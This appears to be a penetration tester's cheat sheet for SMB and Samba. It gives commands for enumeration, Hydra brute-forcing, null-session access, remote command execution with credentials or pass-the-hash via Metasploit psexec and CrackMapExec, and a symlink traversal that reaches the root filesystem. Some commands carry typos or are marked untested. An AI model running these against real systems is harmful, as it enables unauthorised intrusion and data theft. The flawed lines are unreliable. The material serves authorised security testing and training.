## SMB Nmap Scans

+ Quick enum: `sudo nmap -sV -p445 --script=smb-enum* --script-args=unsafe-1 -T4 <IP>`
+ Vuln: `sudo nmap -sV -p445 --script 'not brute and not dos and smb-*' -vv -d --script-args=unsafe=1 -T4 -oA <subdomain>_smb_vuln <IP>`
+ Scan for vulnerabilities:`nmap --script smb-vuln* -p139,445 <IP>`

## NetBIOS Scan

```bash
sudo nbtscan -r <IP>
```

## Listing Shares

+ `smbmap -H <IP>`
+ `echo exit | smbclient -L \\\\<IP>`
+ `nmap --script smb-enum-share -p139,445 <IP>`

## Brute Force Attack
Hydra:
`hydra -e nsr -L <USER_LIST> -P <PASS_LIST> <IP> smb`

## Checking For NULL Sessions
Easy SMB NULL Session access:
```bash
impacket-smbclient <IP>
```

NULL Session Commands:
+ List Shares and Permissions: `smbmap -H <IP>`
+ `rpcclient -U "" -N <IP>` <--- NEEDS TO BE TESTED
+ List Shares: `smbclient -L \\\\<IP>\\<Share Name> -U '' -N`
+ `crackmapexec smb <IP> -u '' -p ''` <--- NEEDS TO BE TESTED

## Authenticated Enumeration
Full scan:
`enum4linux -a <IP>`

User Enumeration:
Enum4Linux: `enum4linux <IP>`

Bash Script for user enumeration:
``` bash
for u in $(cat users.txt);
	do rpcclient -U "" <IP> -N --comand="lookupname $u";
done | grep "User: 1"
```
## Mount Shares
Mount Shares with smbclient: `smbclient \\\\<IP>\\<sharename>`

Mount share with cifs-utils:
``` bash
# Make mount directory
mkdir /mnt/<mount_point>
mount -t cifs \\\\<IP>\\<share> /mnt/<mount_point>
# Navigate to folder
cd /mnt/<mount_point> && ls -als
```
## RCE With Authenticated SMB
RCE can be achieved with known credentials or hash:
+ `msfconsole -q -x "use windows/smb/psexec;set RHOSTS <IP>; set SMBDomain <DOMAIN>;set SMBUser <username>; set SMBPass <password>; run"`
+ `msfconsole -q -x "use windows/smb/psexec;set RHOSTS <IP>; set SMBDomain <DOMAIN>;set SMBUser <username>; set SMBPass <password>; run"`
+ `crackmapexec smb -u <username> -p <password> -x <CMD> <IP>`
+ `crackmapexec smb -u <username> -H <hash> -x '<CMD>' <IP>`

Supported hash formats for CrackMapExec:
+ `LMHash:NTHASH`
+ `NTHASH`

# Samba
## Outdated Samba
Check for Samba version: `sudo nmap --script smb-os-discovery -p <target>`
Searchsploit: `searchsploit <samba> <full_version>`

## Samba Symlink Directory Traversal
Requirements:
+ Writable share
+ Widelinks set to `yes` in the `smb.conf` file

Check for writable share: `smbmap -H <IP>`
If we have a writable share use: `msfconsole -q -x 'use admin/smb/samba_symlink_traversal; set RHOST <target_IP>;set SMBSHARE <writable_share>;run'`

We should receive a `rootfs` directory from the above command

Run: `smbclient \\\\<IP>\\tmp -N`

Then you can navigate into the rootfs folder and then can run SMB commands from the root directory on the machine.
SMB Commands:
+ `get <file>`: Download file
+ `tar <attacker_file_path> *`: Download entire directory into tar file
+ `put <attacker_file>`: Upload the attacker_file